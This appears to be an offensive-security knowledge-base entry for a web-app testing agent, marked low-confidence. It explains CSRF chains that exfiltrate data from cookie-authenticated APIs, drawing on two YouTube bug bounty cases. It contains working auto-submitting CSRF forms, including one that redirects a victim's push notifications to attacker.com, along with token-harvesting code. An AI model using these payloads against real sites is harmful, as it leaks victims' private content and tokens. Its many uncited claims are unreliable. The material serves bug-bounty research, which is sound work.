---
agent: webapp
version: 2
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 2
claims: 105
single_source_claims: 44
uncited_claims: 61
confidence: low
from_proposal: 20261114-085230.json
---

# CSRF on API Endpoints for Data Exfiltration

API endpoints that rely solely on cookie-based authentication without CSRF tokens can be exploited via cross-site request forgery to force victims to perform actions that leak sensitive data to attacker-controlled resources. Unlike traditional CSRF that modifies state, these patterns use CSRF to trigger victim actions that send sensitive tokens, identifiers, or content to attacker endpoints, enabling data exfiltration without directly compromising the victim's session. Also includes service worker-initiated endpoints that may lack CSRF protection applied to page-based requests, enabling notification hijacking and webhook manipulation.

## When this applies

- API endpoints using cookie-based authentication without CSRF tokens
- Remote control or device pairing APIs that accept commands via POST
- Playlist, collection, or resource enumeration endpoints that can be triggered via CSRF
- Features that send tokens or credentials to third-party destinations based on user actions
- APIs that broadcast events or notifications to paired devices
- Any endpoint where forcing a victim action reveals otherwise-hidden data to the attacker
- Push notification registration endpoints, especially those called from service worker contexts
- Webhook and callback URL registration features

## Triage signals

- POST endpoints lacking CSRF tokens in request parameters or headers
- Cookie-based authentication (session cookies, auth cookies) without Bearer tokens
- Remote control features between paired devices (TV remotes, smart home controls, companion apps)
- Playlist or collection endpoints accepting list/collection IDs as parameters
- APIs that send data to attacker-controllable destinations (device IDs, callback URLs, webhook endpoints)
- Response contains tokens (ctt, access tokens, temporary credentials) tied to specific resources
- Referer headers pointing to sw.js or service worker files indicating service worker-initiated requests [620eeb2a39f6c266-webapp]
- Push notification or webhook registration endpoints with parameters like endpoint, p256dh_key, auth_key

## Investigation path

### Test CSRF protection on API endpoints

1. Identify API endpoints that perform privileged actions or enumerate resources *(via HTTP proxy, API documentation, or JavaScript analysis)* [c0ddc935d6760561]
2. Capture legitimate POST requests and systematically remove parameters to find minimal required set *(via Burp Suite parameter analysis)* [c0ddc935d6760561]
3. Create HTML form that POSTs to target endpoint:
   ```html
   <form action="https://target.com/api/bind" method="POST">
     <input name="lounge_token" value="attacker_device_token" />
     <input name="videoId" value="test_video" />
   </form>
   <script>document.forms[0].submit();</script>
   ```
4. Test if victim's cookies are automatically included and action executes without CSRF token [c0ddc935d6760561]
5. Confirm CSRF by triggering the action and observing state change or data flow to attacker resource

### Test parameter manipulation for data enumeration

1. On endpoints accepting single item identifiers, test if they also accept collection identifiers [c0ddc935d6760561]
2. Change parameter names from singular to plural or list-specific formats:
   ```
   videoId → listId
   itemId → collectionId
   resourceId → playlistId
   ```
3. Observe if endpoint returns multiple items or enumerates collection contents [c0ddc935d6760561]
4. Check responses for sensitive identifiers that wouldn't normally be visible to the attacker

### Identify attacker-controllable sinks

1. Determine where forced actions send data: device IDs, callback URLs, event channels [c0ddc935d6760561]
2. Test if attacker can register their own device/endpoint to receive the data
3. Common sinks:
   - Paired device tokens (TV remotes, IoT controllers)
   - Webhook URLs or callback endpoints
   - Event notification channels
   - Third-party integrations
   - Push notification subscription endpoints [620eeb2a39f6c266-webapp]
4. Verify attacker can capture tokens or sensitive data sent to their controlled sink [c0ddc935d6760561]

### Test push notification registration CSRF

1. Locate notification registration endpoints (often /notifications_ajax, /api/notifications/register, etc.) *(via browser DevTools network tab during notification enable flow)* [620eeb2a39f6c266-webapp]
2. Check Referer header—if it points to sw.js or similar service worker file, endpoint may lack CSRF protection [620eeb2a39f6c266-webapp]
3. Generate valid push credentials using Push API:
   ```javascript
   navigator.serviceWorker.register('/sw.js').then(reg => {
     return reg.pushManager.subscribe({
       userVisibleOnly: true,
       applicationServerKey: urlBase64ToUint8Array(vapidPublicKey)
     });
   }).then(sub => console.log(JSON.stringify(sub)));
   ```
4. Extract endpoint, p256dh key, and auth key from subscription object [620eeb2a39f6c266-webapp]
5. Create CSRF form with multipart/form-data encoding:
   ```html
   <form action="https://target.com/notifications_ajax?action_register_device=1" method="POST" enctype="multipart/form-data">
     <input name="endpoint" value="https://attacker.com/push" />
     <input name="p256dh_key" value="[attacker-generated]" />
     <input name="auth_key" value="[attacker-generated]" />
   </form>
   <script>document.forms[0].submit();</script>
   ```
6. Trigger notification on victim account and verify webhook fires to attacker-controlled endpoint [620eeb2a39f6c266-webapp]

### Chain CSRF with predictable resource identifiers

1. Research if target platform has predictable or derivable resource identifiers [c0ddc935d6760561]
2. Common patterns:
   - Channel ID → Uploads playlist ID (YouTube: C→U transformation)
   - Public username → private collection ID
   - Account ID → special view/filter IDs
3. Use CSRF to enumerate derived collections:
   ```html
   <form action="https://target.com/api/play" method="POST">
     <input name="token" value="attacker_device" />
     <input name="listId" value="UU[victim_channel_suffix]" />
   </form>
   ```
4. Capture enumerated items and their associated tokens from attacker-controlled device [c0ddc935d6760561]

### Harvest tokens from forced replay

1. If actions require resource-specific tokens (ctt, vtt, access tokens), use CSRF to force victim to replay actions multiple times [c0ddc935d6760561]
2. Create script that submits CSRF for each resource in enumerated collection:
   ```javascript
   resourceIds.forEach(id => {
     submitCSRF(id); // Each generates token sent to attacker device
   });
   ```
3. Monitor attacker-controlled sink for tokens arriving with each forced action [c0ddc935d6760561]
4. Use harvested tokens to construct direct access URLs or API calls

## Common vulnerable patterns

- **Cookie-only authentication**: Endpoints relying solely on session cookies without CSRF tokens [c0ddc935d6760561]
- **Parameter type confusion**: Endpoints accepting both singular items and collections without proper access control [c0ddc935d6760561]
- **Token broadcasting**: Actions that send tokens to paired devices controllable by attacker [c0ddc935d6760561]
- **Predictable resource derivation**: Public identifiers that can be transformed to access private collections [c0ddc935d6760561]
- **Stateless token generation**: Resource-specific tokens generated on-demand without rate limiting
- **Service worker context gaps**: Endpoints initiated from service workers lacking CSRF protection applied to page requests [620eeb2a39f6c266-webapp]

## Proof of impact

- **Data exfiltration**: Show sensitive data (private video IDs, personal content, tokens) extracted via CSRF chain
- **Token harvesting**: Demonstrate collection of resource-specific access tokens enabling direct unauthorized access
- **Privacy violation**: Prove access to private/unlisted content that should not be visible to attacker
- **Minimal interaction**: Show attack works with single malicious page visit requiring no additional victim actions
- **Scalability**: Document ability to enumerate entire collections automatically
- **Notification hijacking**: Prove attacker receives victim's notifications revealing private activity [620eeb2a39f6c266-webapp]

## Detection ideas

- Monitor for POST requests to sensitive endpoints without CSRF tokens or with missing/invalid tokens
- Alert on parameter name changes in API requests (videoId→listId) that may indicate exploitation attempts
- Detect rapid sequential requests to resource enumeration endpoints from single session
- Flag requests to device control APIs where device token doesn't match session owner
- Monitor for abnormal token generation rates for resource-specific credentials
- Track device pairing events followed immediately by bulk resource access
- Alert on access to derived resource identifiers (Uploads playlists, special collections) via API rather than UI
- Flag notification registration requests with Referer headers pointing to non-service-worker contexts [620eeb2a39f6c266-webapp]
- Detect notification endpoint changes correlated with cross-origin form submissions [620eeb2a39f6c266-webapp]

## Pitfalls

- Not all POST endpoints lacking CSRF tokens are vulnerable; verify cookies are actually used for authentication
- Some actions may appear to succeed but not actually leak data; confirm the full chain to attacker-controlled sink
- Testing may require creating multiple accounts and actual paired devices; cloud instances or VMs can substitute
- Programs may classify data exfiltration CSRF higher severity than state-changing CSRF; emphasize privacy impact
- Token harvesting may be rate-limited even if CSRF isn't protected; document both vulnerabilities separately
- Browser CORS policies may limit some CSRF attacks; test with form submissions rather than fetch/XHR
- Service worker-initiated requests may require different proof-of-concept techniques than page-based CSRF [620eeb2a39f6c266-webapp]
- Parameters like p256dh_key and auth_key are client-generated and don't serve as CSRF protection [620eeb2a39f6c266-webapp]

## Related techniques

- Classic CSRF for state-changing actions
- CORS misconfiguration enabling credential theft
- IDOR/BOLA for direct unauthorized access
- WebSocket CSRF
- Token replay attacks
- SMTP injection via CRLF (when email routing features have CSRF gaps)

## Real-world cases

- YouTube Lounge API (Google VRP): /bind endpoint lacked CSRF protection, allowing attacker to control victim's paired TVs via malicious page. By changing videoId parameter to listId and using predictable Uploads playlist ID (channel ID C→U transformation), attacker forced victim to play all private videos on attacker-controlled TV. Each play event sent ctt tokens to attacker's TV, enabling construction of direct video access URLs. Proved by harvesting tokens for all private videos from single page visit. $6,000 bounty. [c0ddc935d6760561]
- YouTube Push Notification Registration (Google VRP): /notifications_ajax?action_register_device=1 endpoint lacked CSRF protection because requests originated from service worker (Referer: https://www.youtube.com/sw.js). Attacker generated valid Push API credentials locally (endpoint, p256dh_key, auth_key) and submitted via CSRF form with multipart/form-data encoding, hijacking victim's notification webhook to attacker-controlled endpoint. Notifications leaked private activity information. $3,133.70 bounty. [620eeb2a39f6c266-webapp]

## Open questions

- Were there other endpoints in the YouTube Lounge API that lacked CSRF protection beyond /bind? [c0ddc935d6760561]
- Could the same playlist enumeration technique work with other special playlists like Watch Later or Liked Videos to exfiltrate viewing history? [c0ddc935d6760561]
- How common is the pattern of CSRF enabling token harvesting in other paired-device ecosystems (smart home, IoT, streaming devices)?
- Do other Google APIs use similar cookie-based auth without CSRF tokens that could be exploited in similar ways?
- Are other YouTube service worker endpoints missing CSRF protection? [620eeb2a39f6c266-webapp]
- Could notification hijacking be used for social engineering or triggering other attacks beyond information disclosure? [620eeb2a39f6c266-webapp]

## Takeaways

- When testing paired-device or remote-control features, check if the control endpoint has CSRF protection by removing CSRF tokens from POST requests and testing if actions still execute [c0ddc935d6760561]
- If an API accepts both single items and collections (video vs playlist), test both parameter names (videoId vs listId) to see if one path reveals more data than intended [c0ddc935d6760561]
- On platforms with special owner-only views of collections (like YouTube's Uploads playlist), check if those views can be forced via CSRF to enumerate private items [c0ddc935d6760561]
- When an action requires a single-use or scoped token (like ctt, vtt, access tokens), see if you can replay the action multiple times to harvest multiple tokens by forcing repeated victim actions via CSRF [c0ddc935d6760561]
- After reducing parameters in an intercepted request, if only one unpredictable value remains (lounge_token, device_id) and no CSRF token, test whether it can be obtained by an attacker (like registering your own device) [c0ddc935d6760561]
- Predictable ID transformations (channel ID → playlist ID via character substitution) are worth checking across different resource types in the same service [c0ddc935d6760561]
- CSRF on API endpoints can be more severe than traditional CSRF when it enables data exfiltration rather than just state changes; emphasize privacy impact and token harvesting in reports [c0ddc935d6760561]
- When testing notification features, check the Referer header on registration requests—if it points to sw.js or service worker files, the endpoint may lack CSRF protection that page-based requests have [620eeb2a39f6c266-webapp]
- Use the Push API (navigator.serviceWorker + pushManager.subscribe) to generate valid notification credentials locally, then replay them in a CSRF form to hijack victim's notification webhook [620eeb2a39f6c266-webapp]
- Service worker-initiated requests are a distinct attack surface from regular page requests—enumerate and test them separately for CSRF and authorization issues [620eeb2a39f6c266-webapp]
- Parameters like endpoint, p256dh_key, auth_key in push notification flows are client-generated and don't serve as CSRF protection; their presence doesn't mean the endpoint is secure [620eeb2a39f6c266-webapp]

## Sources

- [c0ddc935d6760561](https://bugs.xdavidhu.me/google/2021/04/05/i-built-a-tv-that-plays-all-of-your-private-youtube-videos/)
- [620eeb2a39f6c266-webapp](https://hackademic.co.in/youtube-bug/)